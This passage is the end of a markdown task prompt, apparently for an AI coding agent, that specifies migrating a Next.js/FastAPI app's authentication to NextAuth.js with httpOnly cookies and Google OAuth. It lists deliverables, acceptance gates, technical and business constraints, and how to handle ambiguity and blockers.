   - Tests: `tests/unit/core/test_nextauth.py`, `tests/integration/api/test_auth.py`

3. **Documentation**:
   - Update `docs/architecture.md` with NextAuth.js section
   - Update `README.md` with new login flow
   - Create `docs/AUTHENTICATION.md` with detailed auth guide

### Test Results
- Unit test coverage report (>80%)
- Integration test results (all passing)
- E2E test results (all passing)
- Manual testing checklist (signed off)

### Deployment Artifacts
- Environment variables documented
- Google OAuth credentials configured
- Database migration executed
- Deployment verified in production

---

## Acceptance Criteria

**HARD GATES** (Must pass before merge):
- [ ] Zero `localStorage` JWT references in codebase
- [ ] All tests passing (unit, integration, E2E)
- [ ] Security audit passed (no HIGH/CRITICAL issues)
- [ ] Manual testing checklist complete
- [ ] Code review approved by second developer

**SOFT GATES** (Can address post-merge):
- [ ] Performance benchmarks met
- [ ] Documentation updated
- [ ] Google OAuth tested with real account

---

## Notes & Constraints

### Technical Constraints
- Next.js 16 App Router (not Pages Router)
- React 19 (latest version)
- FastAPI async/await required
- PostgreSQL 15+ database
- Cannot modify users table schema (except adding google_id)

### Business Constraints
- Zero downtime migration (if possible)
- All existing users must be able to re-login
- No data loss (existing users preserved)

### Timeline
- **Target**: 3-4 days (20-25 hours)
- **Critical Path**: NextAuth.js migration blocks security audit
- **Deadline**: Must complete before Week 4 security audit

---

## Questions & Clarifications

If you encounter ambiguity, document decisions and continue with **MOST SECURE** option:

**Authentication Strategy**:
- ✅ Use NextAuth.js (industry standard, secure by default)
- ✅ httpOnly cookies (immune to XSS)
- ✅ SameSite=lax (CSRF protection)

**Migration Strategy**:
- ✅ Hard cutover (simpler, acceptable for pre-launch)
- ❌ Gradual migration (only if existing users >1000)

**Testing Strategy**:
- ✅ Comprehensive E2E tests with Playwright
- ✅ 80%+ unit test coverage
- ✅ Manual testing checklist

---

## Contact & Support

**For Questions**:
- Review `docs/CLAUDE.md` (project context)
- Review `docs/architecture.md` (system architecture)
- Review `claudedocs/SECURITY_HARDENING_CHECKLIST.md` (security requirements)

**For Blockers**:
- Document blocker with context (what, why, impact)
- Propose solution options with trade-offs
- Continue with adjacent tasks while awaiting decision

---

**END OF PROMPT**

**Expected Output**: Fully working, fully tested, production-ready NextAuth.js authentication system with httpOnly cookies, Google OAuth, password reset, and comprehensive test coverage.
